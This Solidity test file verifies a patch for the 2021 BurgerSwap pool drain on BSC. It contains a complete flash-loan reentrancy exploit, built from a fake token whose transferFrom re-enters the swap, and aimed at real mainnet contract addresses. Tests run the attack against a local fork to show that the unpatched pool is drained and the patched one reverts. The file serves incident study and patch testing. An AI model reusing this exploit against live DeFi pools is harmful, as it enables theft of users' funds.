// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import "forge-std/Test.sol";

// Patch verification for the BurgerSwap (May 2021) drain.
//
// The fix (patch/fix.diff): DemaxPair.swap() restores Uniswap V2's constant-product
// check, require(balance0 * balance1 >= reserve0 * reserve1). The patched runtime in
// patch/runtime/<address>.hex is the patched DemaxPair source compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. It is etched over the BURGER/WBNB pair (the victim pool).
//
// Run: _shared/run_poc.sh 2021-05-BurgerSwap_exp --match-path test/BurgerSwap_patch.sol -vv

interface IERC20Like {
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IDemaxPlatformLike {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);

    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] memory path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);

    function getAmountsOut(uint256 amountIn, address[] memory path) external view returns (uint256[] memory amounts);
}

interface IDemaxDelegateLike {
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);
}

interface IFlashPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes memory data) external;
}

interface IDemaxPairLike {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant BURGER = IERC20Like(0xAe9269f27437f0fcBC232d39Ec814844a51d6b8f);
IFlashPair constant USDT_WBNB = IFlashPair(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
IDemaxPlatformLike constant PLATFORM = IDemaxPlatformLike(0xBf6527834dBB89cdC97A79FCD62E6c08B19F8ec0);
IDemaxDelegateLike constant DELEGATE = IDemaxDelegateLike(0xd0dd735851C1Ca61d0324291cCD3959d2153A88d);
address constant BURGER_WBNB_PAIR = 0x7ac55ac530f2C29659573Bde0700c6758D69e677; // token0 = BURGER, token1 = WBNB

/// The DeFiHackLabs attack from test/BurgerSwap_exp.sol, moved into its own contract so
/// it can run against both versions (same flash loan, same calls, same amounts).
contract BurgerAttacker {
    BurgerFakeToken internal FAKE;

    function run() external {
        USDT_WBNB.swap(0, 6_047_132_230_250_298_663_393, address(this), "Flashloan 6047 WBNB");
    }

    function pancakeCall(address, uint256, uint256 amount1, bytes memory) public {
        WBNB.approve(address(PLATFORM), type(uint256).max);
        BURGER.approve(address(PLATFORM), type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BURGER);
        PLATFORM.swapExactTokensForTokens(WBNB.balanceOf(address(this)), 0, path, address(this), type(uint256).max);

        FAKE = new BurgerFakeToken(address(this));
        FAKE.approve(address(PLATFORM), type(uint256).max);
        BURGER.approve(address(DELEGATE), type(uint256).max);
        DELEGATE.addLiquidity(address(FAKE), address(BURGER), 100, 45_452 ether, 0, 0, type(uint256).max);

        FAKE.enableExploit();

        address[] memory path2 = new address[](3);
        path2[0] = address(FAKE);
        path2[1] = address(BURGER);
        path2[2] = address(WBNB);
        PLATFORM.swapExactTokensForTokens(1 ether, 0, path2, address(this), type(uint256).max);

        path[0] = address(WBNB);
        path[1] = address(BURGER);
        PLATFORM.swapTokensForExactTokens(108_791 ether, 494 ether, path, address(this), type(uint256).max);

        WBNB.transfer(address(USDT_WBNB), amount1 * 1000 / 997);
    }

    function enter() public {
        address[] memory path = new address[](2);
        path[0] = address(BURGER);
        path[1] = address(WBNB);
        PLATFORM.swapExactTokensForTokens(45_452 ether, 0, path, address(this), type(uint256).max);
        FAKE.disableExploit();
    }
}

contract BurgerFakeToken {
    uint256 public totalSupply = 100 ether;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    BurgerAttacker private immutable exploit;
    bool private isExploiting;

    constructor(address main) {
        balanceOf[main] = 99 ether;
        exploit = BurgerAttacker(main);
    }

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool) {
        unchecked {
            allowance[sender][msg.sender] -= amount;
            balanceOf[sender] -= amount;
            balanceOf[recipient] += amount;
        }
        if (isExploiting) exploit.enter();
        return true;
    }

    function enableExploit() public {
        isExploiting = true;
    }

    function disableExploit() public {
        isExploiting = false;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return true;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }
}

contract BurgerSwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7ac55ac530f2c29659573bde0700c6758d69e677.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 7_781_159);
        vm.label(BURGER_WBNB_PAIR, "BURGER/WBNB DemaxPair");
        vm.label(address(PLATFORM), "DemaxPlatform");
    }

    function _applyPatch() internal {
        vm.etch(BURGER_WBNB_PAIR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// CREATE2 with a fixed salt: the fork state already has code at this test
    /// contract's first CREATE address (CreateCollision).
    function _deployAttacker() internal returns (BurgerAttacker) {
        return new BurgerAttacker{salt: bytes32(uint256(0xb0))}();
    }

    function _k() internal view returns (uint256) {
        (uint112 r0, uint112 r1,) = IDemaxPairLike(BURGER_WBNB_PAIR).getReserves();
        return uint256(r0) * uint256(r1);
    }

    /// Control: the unpatched pair is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolWbnbBefore = WBNB.balanceOf(BURGER_WBNB_PAIR);
        BurgerAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 poolWbnbAfter = WBNB.balanceOf(BURGER_WBNB_PAIR);
        emit log_named_decimal_uint("vulnerable: pool WBNB before", poolWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB after", poolWbnbAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker BURGER", BURGER.balanceOf(address(attacker)), 18);
        assertGt(WBNB.balanceOf(address(attacker)), 2_000 ether, "vulnerable pair should be drained");
        assertLt(poolWbnbAfter, poolWbnbBefore - 2_000 ether, "pool loses its WBNB");
    }

    /// The patched pair: the stale second payout breaks x*y=k and reverts; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWbnbBefore = WBNB.balanceOf(BURGER_WBNB_PAIR);
        uint256 poolBurgerBefore = BURGER.balanceOf(BURGER_WBNB_PAIR);
        uint256 kBefore = _k();
        BurgerAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes("DEMAX PAIR : K"));
        attacker.run();
        emit log_named_decimal_uint("patched: pool WBNB after", WBNB.balanceOf(BURGER_WBNB_PAIR), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(BURGER_WBNB_PAIR), poolWbnbBefore, "pool keeps its WBNB");
        assertEq(BURGER.balanceOf(BURGER_WBNB_PAIR), poolBurgerBefore, "pool keeps its BURGER");
        assertEq(_k(), kBefore, "reserves unchanged");
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// The patch keeps the pool working: honest swaps in both directions get the quoted
    /// output and the pool's reserve product never falls.
    function test_patched_honestSwapsStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(WBNB), alice, 10 ether);

        vm.startPrank(alice);
        WBNB.approve(address(PLATFORM), type(uint256).max);
        BURGER.approve(address(PLATFORM), type(uint256).max);

        address[] memory buy = new address[](2);
        buy[0] = address(WBNB);
        buy[1] = address(BURGER);
        uint256 quotedBurger = PLATFORM.getAmountsOut(10 ether, buy)[1];
        uint256 k0 = _k();
        PLATFORM.swapExactTokensForTokens(10 ether, quotedBurger, buy, alice, block.timestamp);
        uint256 gotBurger = BURGER.balanceOf(alice);
        assertEq(gotBurger, quotedBurger, "WBNB -> BURGER pays the quote");
        assertGe(_k(), k0, "k does not fall on a buy");

        address[] memory sell = new address[](2);
        sell[0] = address(BURGER);
        sell[1] = address(WBNB);
        uint256 quotedWbnb = PLATFORM.getAmountsOut(gotBurger, sell)[1];
        uint256 k1 = _k();
        PLATFORM.swapExactTokensForTokens(gotBurger, quotedWbnb, sell, alice, block.timestamp);
        vm.stopPrank();

        assertEq(WBNB.balanceOf(alice), quotedWbnb, "BURGER -> WBNB pays the quote");
        assertGt(quotedWbnb, 9.9 ether, "round trip only costs the swap fees");
        assertGe(_k(), k1, "k does not fall on a sell");
        emit log_named_decimal_uint("patched: alice bought BURGER", gotBurger, 18);
        emit log_named_decimal_uint("patched: alice sold back for WBNB", quotedWbnb, 18);
    }
}
